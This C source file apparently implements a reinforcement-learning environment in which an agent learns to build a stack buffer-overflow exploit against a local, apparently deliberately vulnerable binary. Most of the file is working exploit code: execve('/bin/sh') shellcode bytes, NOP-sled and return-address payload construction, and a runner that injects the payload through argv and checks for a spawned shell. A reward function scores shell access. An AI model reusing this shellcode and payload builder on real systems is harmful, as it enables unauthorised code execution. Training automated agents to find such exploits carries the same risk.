#define _POSIX_C_SOURCE 200809L
#include "agent_impl_3.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/wait.h>
#include <signal.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdbool.h>

#define MAX_BLOCKS  128
#define OFFSET_SC   (MAX_BLOCKS + 1)        // 129
#define OFFSET_RET  (2 * (MAX_BLOCKS + 1))  // 258
#define STATE_CRASH (4 * (MAX_BLOCKS + 1))  // 516
#define STATE_PWNED (STATE_CRASH + 1)       // 517

// Shellcode Linux x86 (32 bits) protégé contre l'écrasement par sa propre pile (sub esp, 0x40)
// 32 octets exacts, aucun octet nul (\x00)
static const unsigned char SHELLCODE[] =
    "\x83\xec\x40"                  // sub esp, 0x40
    "\x31\xc0\x50\x68\x2f\x2f\x73\x68"
    "\x68\x2f\x62\x69\x6e\x89\xe3\x50"
    "\x53\x89\xe1\x31\xd2\xb0\x0b\xcd\x80"
    "\x90\x90\x90\x90";

#define SHELLCODE_LEN 32

int initExploitContext(ExploitContext *ctx, const char *binaryPath) {
    memset(ctx, 0, sizeof(ExploitContext));
    ctx->binaryPath = binaryPath;

    int outPipe[2];
    if (pipe(outPipe) == -1) return -1;

    pid_t pid = fork();
    if (pid == 0) {
        close(outPipe[0]);
        dup2(outPipe[1], STDOUT_FILENO);
        close(outPipe[1]);

        int devNull = open("/dev/null", O_RDONLY);
        if (devNull != -1) {
            dup2(devNull, STDIN_FILENO);
            close(devNull);
        }

        // Référence de 80 octets pour stabiliser BUFFER_ADDR sur la pile
        char dummyArg[81];
        memset(dummyArg, 'A', 80);
        dummyArg[80] = '\0';

        char *argv[] = {(char *)binaryPath, dummyArg, NULL};
        char *envp[] = {NULL};
        execve(binaryPath, argv, envp);
        _exit(1);
    }

    close(outPipe[1]);
    FILE *fp = fdopen(outPipe[0], "r");
    char line[128];
    while (fp && fgets(line, sizeof(line), fp)) {
        if (sscanf(line, "BUFFER_ADDR=%lx", &ctx->bufferAddr) == 1) {
            break;
        }
    }
    if (fp) fclose(fp);
    waitpid(pid, NULL, 0);

    return (ctx->bufferAddr != 0) ? 0 : -1;
}

void savePayloadToFile(ExploitContext *ctx, const char *filename) {
    FILE *f = fopen(filename, "wb");
    if (!f) return;
    fwrite(ctx->payload, 1, ctx->len, f);
    fclose(f);
}

void exploitReset(void *envContext) {
    ExploitContext *ctx = (ExploitContext *)envContext;
    memset(ctx->payload, 0, sizeof(ctx->payload));
    ctx->len = 0;
    ctx->shellcodePlaced = false;
    ctx->retPlaced = false;
}

/* Actions métier */

void addNopSled4(void *args) {
    ExploitContext *ctx = (ExploitContext *)args;
    if (ctx->len + 4 >= sizeof(ctx->payload)) return;

    memset(ctx->payload + ctx->len, 0x90, 4);
    ctx->len += 4;
    if (ctx->verbose) printf("[Action] +4 NOPs (len = %zu)\n", ctx->len);
}

void addNopSled8(void *args) {
    ExploitContext *ctx = (ExploitContext *)args;
    if (ctx->len + 8 >= sizeof(ctx->payload)) return;

    memset(ctx->payload + ctx->len, 0x90, 8);
    ctx->len += 8;
    if (ctx->verbose) printf("[Action] +8 NOPs (len = %zu)\n", ctx->len);
}

void putShellcodeBefore(void *args) {
    ExploitContext *ctx = (ExploitContext *)args;
    if (ctx->shellcodePlaced || ctx->len + SHELLCODE_LEN >= sizeof(ctx->payload)) return;

    memcpy(ctx->payload + ctx->len, SHELLCODE, SHELLCODE_LEN);
    ctx->len += SHELLCODE_LEN;
    ctx->shellcodePlaced = true;
    if (ctx->verbose) printf("[Action] +16 NOPs + Shellcode AVANT RetAddr (len = %zu)\n", ctx->len);
}

void putRetAddr(void *args) {
    ExploitContext *ctx = (ExploitContext *)args;
    if (ctx->len + 4 >= sizeof(ctx->payload)) return;

    uint32_t target = (uint32_t)(ctx->bufferAddr + 8);

    memcpy(ctx->payload + ctx->len, &target, sizeof(target));
    ctx->len += 4;
    ctx->retPlaced = true;

    if (ctx->verbose) printf("[Action] Ecriture RetAddr 0x%x (len = %zu)\n", target, ctx->len);
}

void putShellcodeAfter(void *args) {
    ExploitContext *ctx = (ExploitContext *)args;
    size_t addedLen = 4 + 32 + SHELLCODE_LEN;
    if (ctx->shellcodePlaced || ctx->len + addedLen >= sizeof(ctx->payload)) return;

    int delta = (int)(ctx->len + addedLen) - 80;
    uint32_t target = (uint32_t)((ctx->bufferAddr - delta) + ctx->len + 4 + 16);

    memcpy(ctx->payload + ctx->len, &target, 4);
    ctx->len += 4;

    memset(ctx->payload + ctx->len, 0x90, 32);
    ctx->len += 32;

    memcpy(ctx->payload + ctx->len, SHELLCODE, SHELLCODE_LEN);
    ctx->len += SHELLCODE_LEN;
    ctx->shellcodePlaced = true;
    ctx->retPlaced = true;
    if (ctx->verbose) printf("[Action] RetAddr (0x%x) + 32 NOPs + Shellcode APRES (len = %zu)\n", target, ctx->len);
}

/* Exécution du binaire cible via argv[1] */
int runTargetBinary(ExploitContext *ctx) {
    const char *flagFile = "/dev/shm/pwned_ok";
    unlink(flagFile);

    char argBuf[513];
    size_t copyLen = (ctx->len < 512) ? ctx->len : 512;
    memcpy(argBuf, ctx->payload, copyLen);
    argBuf[copyLen] = '\0';

    int inPipe[2];
    if (pipe(inPipe) == -1) return 0;

    pid_t pid = fork();
    if (pid == 0) {
        close(inPipe[1]);
        dup2(inPipe[0], STDIN_FILENO);
        close(inPipe[0]);

        int devNull = open("/dev/null", O_WRONLY);
        if (devNull != -1) {
            dup2(devNull, STDOUT_FILENO);
            dup2(devNull, STDERR_FILENO);
            close(devNull);
        }

        alarm(1);

        char *argv[] = {(char *)ctx->binaryPath, argBuf, NULL};
        char *envp[] = {NULL};
        execve(ctx->binaryPath, argv, envp);
        _exit(1);
    }

    close(inPipe[0]);
    const char *probe = "touch /dev/shm/pwned_ok\nexit\n";
    ssize_t w = write(inPipe[1], probe, strlen(probe));
    (void)w;
    close(inPipe[1]);

    int status = 0;
    waitpid(pid, &status, 0);

    if (access(flagFile, F_OK) == 0) {
        unlink(flagFile);
        return 2; // Shell_PWNED
    }

    if (WIFSIGNALED(status) || (WIFEXITED(status) && WEXITSTATUS(status) == 139)) {
        return 1; // Crash_RIP
    }

    return 0; // Normal
}

int exploitStep(int state, int action, float *reward, void *envContext) {
    ExploitContext *ctx = (ExploitContext *)envContext;

    if (state == STATE_CRASH || state == STATE_PWNED) {
        *reward = 0.0f;
        return state;
    }

    // Tant que shellcodePlaced == false : on ne peut mettre que des NOPs (0, 1) ou le Shellcode (2)
    if (!ctx->shellcodePlaced && action == 3) {
        *reward = -2.0f;
        return state;
    }
    // Une fois shellcodePlaced == true : on ne peut plus mettre de NOPs ni de 2e Shellcode, uniquement RetAddr (3)
    if (ctx->shellcodePlaced && action != 3) {
        *reward = -2.0f;
        return state;
    }
    // Une seule RetAddr autorisée
    if (ctx->retPlaced && action == 3) {
        *reward = -2.0f;
        return state;
    }

    switch (action) {
        case 0: addNopSled8(ctx); break;
        case 1: addNopSled4(ctx); break;
        case 2: putShellcodeBefore(ctx); break;
        case 3: putRetAddr(ctx); break;
    }

    int res = runTargetBinary(ctx);

    if (res == 2) {
        *reward = 500.0f;
        return STATE_PWNED;
    }

    int block = (int)(ctx->len / 4);
    if (block >= MAX_BLOCKS) {
        *reward = -10.0f;
        return STATE_CRASH;
    }

    if (res == 1) {
        // Crash = il est allé trop loin ou a sauté au mauvais endroit
        *reward = -1.0f;
        return block + (ctx->shellcodePlaced ? OFFSET_SC : 0) + (ctx->retPlaced ? OFFSET_RET : 0);
    }

    *reward = -0.5f;
    return block + (ctx->shellcodePlaced ? OFFSET_SC : 0) + (ctx->retPlaced ? OFFSET_RET : 0);
}
